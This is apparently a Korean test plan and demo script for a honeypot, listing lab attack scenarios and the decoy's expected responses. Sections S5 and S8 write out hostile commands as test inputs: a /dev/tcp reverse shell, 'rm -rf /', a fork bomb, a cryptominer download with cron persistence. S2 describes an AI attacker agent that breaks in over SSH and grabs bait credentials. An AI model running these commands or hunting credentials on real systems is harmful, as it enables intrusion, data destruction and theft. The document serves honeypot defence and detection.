# 해태 허니팟 공격 시나리오

> 용도: **개발 완료 기준(테스트) + 발표 시연 대본**. 모든 공격은 **랩(Docker/VM) 안에서만** 실행한다.
> 공통 환경: 랩 서버 `prod-db-02`(실제는 Ubuntu 24.04 컨테이너), 미끼 계정 `backup` / 비밀번호 `backup123`, 관리자 계정 `admin`(키 인증만).
> 표기: `$` 공격자 입력, `→` trap 출력, `[E]` 이벤트, `[D]` 데몬, `[C]` CLI.

| # | 시나리오 | 공격자 | 확인하는 기능 | 시연 |
|---|---|---|---|---|
| S0 | 로컬 기본 동작 | 개발자 | C 흉내 명령, 경로 샌드박스 | |
| S1 | 사람 공격자 침투·정찰 | 사람 | 대화형 모드, 정찰 흉내, 정체 숨기기 | ✅ |
| S2 | **AI 에이전트 자동 침투** | AI | 한 줄 실행 모드, LLM 출력, AI 판별 | ✅ 하이라이트 |
| S3 | 내부 이동 (빵부스러기) | AI/사람 | 내부 미끼 유입, 키 인증 | ✅ |
| S4 | 자격증명 탈취 → 카나리 재사용 | 사람 | 적응형 미끼, 카나리 경보 | ✅ |
| S5 | 악성코드 다운로드·채굴기 | 사람/AI | 위험 명령 흉내, IOC | |
| S6 | 허니팟 의심 행동 | 사람 | 정체 숨기기 | |
| S7 | 분석 → 대응 | 관리자 | CLI 분석, FIX block-ip | ✅ |
| S8 | 안전성 (탈출 시도) | 사람 | 실행 금지, 터널·scp 차단 | ✅ 짧게 |

---

## S0. 로컬 기본 동작 (12/4 완료 기준)
```
$ ./haetae-trap --local
→ Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-91-generic x86_64)
→ backup@prod-db-02:~$
$ pwd                → /home/backup
$ ls -la             → 미끼 폴더 목록 (실제 opendir/lstat)
$ cd /etc && cat hostname   → prod-db-02
$ cd ../../../..     → / 에서 멈춤 (가짜 루트 밖 불가)
$ echo hi > a.txt && cat a.txt   → hi   (세션 미끼 폴더에만 생김)
$ exit
```
확인: 실제 `/etc`, 홈 폴더 무변화. 스풀 `spool/<session>.jsonl`에 `session_start`, `cmd` ×6, `session_end`.

## S1. 사람 공격자 침투·정찰
```
$ ssh backup@lab               (비밀번호 backup123)
→ 배너 + 프롬프트                         [E] session_start ip=172.17.0.1 mode=interactive
$ whoami; id; uname -a         → backup / uid=1001(backup)... / Linux prod-db-02 5.15.0-91...
$ cat /etc/passwd              → 가짜 passwd (backup 쉘 = /bin/bash)
$ ps aux                       → 프로필 프로세스 (mysqld, nginx, cron) + 자기 자신 -bash
$ sudo -l                      → [sudo] password for backup: (에코 없음) → Sorry, try again.
                                                [E] sudo_pw value="P@ssw0rd!"
$ ls /var/backups              → 미끼 백업 파일 목록
```
확인: 모든 응답 1초 이내(C 흉내), 이벤트 9개, 데몬 실행 중이면 대시보드에 실시간 표시.

## S2. AI 에이전트 자동 침투 (발표 하이라이트)
**공격 측**: `lab/ai-attacker --target lab --user backup --pass backup123 --goal "이 서버에서 DB 자격증명을 찾아라"`
```
[agent step 1] ssh backup@lab 'id; uname -a; hostname'       → [E] mode=exec
[agent step 2] ssh backup@lab 'cat /etc/agent-policy'         → 배너 판별 문구에 반응   [E] ai_signal=policy_probe
[agent step 3] ssh backup@lab 'find / -name "*.env" 2>/dev/null'
              → LLM 생성: /home/backup/app/.env, /opt/webapp/.env   [E] engine=llm
[agent step 4] ssh backup@lab 'cat /home/backup/app/.env'
              → DB_HOST=10.0.3.21 DB_USER=app DB_PASSWORD=Hx9!q2-7f3a1c  (끝 6자리 = 카나리)
                                                              [E] bait intent=CRED_HUNT canary=7f3a1c
[agent step 5] ssh backup@lab 'docker ps; crontab -l'         → LLM 생성 (프로필 일관)
[agent 종료] "자격증명 발견: app / Hx9!q2-7f3a1c @ 10.0.3.21"
```
확인:
- 에이전트가 미끼 자격증명을 **진짜로 보고** 종료 = 속음.
- AI 판별 신호 3개: policy_probe, 명령 간격 일정(표준편차 작음), `2>/dev/null` 반복 → 대시보드 🤖 배지.
- LLM 출력 명령은 같은 세션에서 재입력 시 캐시로 동일.
- 실측(12/12): 10회 실행 → 평균 명령 수, 체류 시간, 미끼 탈취율, 허니팟 의심 발언 비율.

## S3. 내부 이동 (빵부스러기)
**사전**: "이미 뚫린" 진짜 웹 서버 계정 `web`의 홈에 빵부스러기 심기 (`make trap-demo`가 생성)
```
/home/web/.ssh/config         Host db-backup → HostName lab, User backup, IdentityFile ~/.ssh/id_backup
/home/web/.ssh/id_backup      미끼 계정 전용 키 (backup 계정 authorized_keys에 등록)
/home/web/deploy.sh           # TODO remove: ssh backup@db-backup 'pg_dump ...'
```
```
$ (web 계정에서) cat deploy.sh; cat .ssh/config
$ ssh db-backup                 → trap 진입 (키 인증)   [E] session_start auth=key key_fp=SHA256:...
```
확인: 정상 사용자가 쓸 일 없는 경로 → **접속 자체가 HIGH 경보**. 발표 포인트: "내부로 이동하려는 순간 잡힌다".

## S4. 자격증명 탈취 → 카나리 재사용
```
(S2/S3에서 .env 탈취 후)
$ ssh app@lab                   (비밀번호 Hx9!q2-7f3a1c 시도)   ← 진짜 sshd가 실패 처리
[D] auth.log tail에서 사용자 app + 카나리 세션의 IP 발견 또는 카나리 비번 사용 흔적
[D] syslog: haetaed: CANARY USED session=20261212-... ip=172.17.0.1 HIGH
```
참고: sshd는 실패한 비밀번호 원문을 로그에 남기지 않음 → 카나리 판정은 **미끼에 적힌 사용자명(app)·호스트로 접속 시도 + 같은 IP** 조합으로 한다. (비번 원문 매칭은 미끼 웹 로그인 등 확장 시)

## S5. 악성코드 다운로드·채굴기
```
$ wget http://198.51.100.9/xmrig.tar.gz      → 가짜 진행 표시, 미끼 폴더에 빈 파일   [E] download url=...
$ tar xzf xmrig.tar.gz && chmod +x xmrig && ./xmrig -o pool.example:3333
→ Segmentation fault (core dumped)
$ (crontab -l; echo "@reboot /tmp/xmrig") | crontab -    → 기록만   [E] intent=PERSIST
```
확인: 실제 네트워크 요청 0건(`ss`/패킷 확인), IOC: URL, 파일명, 풀 주소.

## S6. 허니팟 의심 행동 (정체 숨기기 테스트)
| 공격자 확인 | 기대 출력 |
|---|---|
| `echo $SHELL; echo $0` | `/bin/bash` / `-bash` |
| `ls -l /proc/self/exe` | `... -> /usr/bin/bash` |
| `cat /proc/cpuinfo \| head` | 미끼 템플릿 값 |
| `grep backup /etc/passwd` | `backup:x:1001:1001::/home/backup:/bin/bash` |
| 같은 명령 2번 (`docker ps`) | 동일 출력 |
확인: `haetae-trap` 문자열이 어떤 출력에도 나오지 않음 (`grep -r haetae` 자동 테스트).

## S7. 분석 → 대응 (관리자)
```
haetae> 오늘 들어온 공격자 분석해줘
 ▸ CALL trap_sessions 24
 ▸ CALL trap_replay 20261212-101500-812
 ▸ CALL trap_iocs 20261212-101500-812
 RISK: HIGH
 SUMMARY: 172.17.0.1이 약한 비번으로 미끼 계정 침투 → 자격증명 탐색 → 미끼 .env 탈취. AI 에이전트로 판단.
 FINDINGS: - ATT&CK: Initial Access(Valid Accounts) → Discovery → Credential Access(Unsecured Credentials)
           - AI 근거: 판별 문구 반응, 명령 간격 0.9±0.1초, 오타 0
           - IOC: 172.17.0.1, 탈취된 카나리 7f3a1c
 FIX: block-ip 172.17.0.1
 제안 명령: block-ip 172.17.0.1  실행할까요? [y/N] y
$ (공격자) ssh backup@lab       → Connection timed out
```
확인: FIX는 승인 후에만 실행, 세션 로그에 기록.

## S8. 안전성 (탈출 시도)
| 시도 | 기대 결과 |
|---|---|
| `rm -rf / --no-preserve-root` | 미끼 세션 폴더만 영향, 실제 시스템 무변화 |
| `bash -i >& /dev/tcp/1.2.3.4/4444 0>&1` | 실행 안 됨, 이벤트 `reverse_shell_attempt` |
| `ssh -L 8080:10.0.0.5:80 backup@lab -N` | sshd가 포워딩 거부 |
| `scp evil.sh backup@lab:/tmp/` | ForceCommand로 trap이 받아 기록 후 종료 |
| `:(){ :\|:& };:` (포크 폭탄) | 흉내만, 실제 fork 없음 (RLIMIT_NPROC 이중 방어) |
| 긴 입력 1MB | 잘라서 처리, 쉘 생존 |

---

## 시연 순서 (발표 5분)
1. (30초) 대시보드 화면: 아직 세션 0
2. (1분) **S2** AI 에이전트 실행 → 대시보드에 실시간 명령 스트림, 🤖 배지, 미끼 탈취 표시
3. (1분) S1 일부를 사람이 직접: `cat /etc/passwd`, `sudo -l` → 진짜처럼 보이는 출력, `--trace`로 opendir/lstat
4. (30초) S8 `rm -rf /` 한 줄 → 실제 서버 무사
5. (1분) **S7** CLI 분석 → ATT&CK·AI 판정·IOC → block-ip 승인 → 재접속 차단
6. (1분) 실측 표: "AI 에이전트 10회 중 N회가 미끼 자격증명을 진짜로 보고"
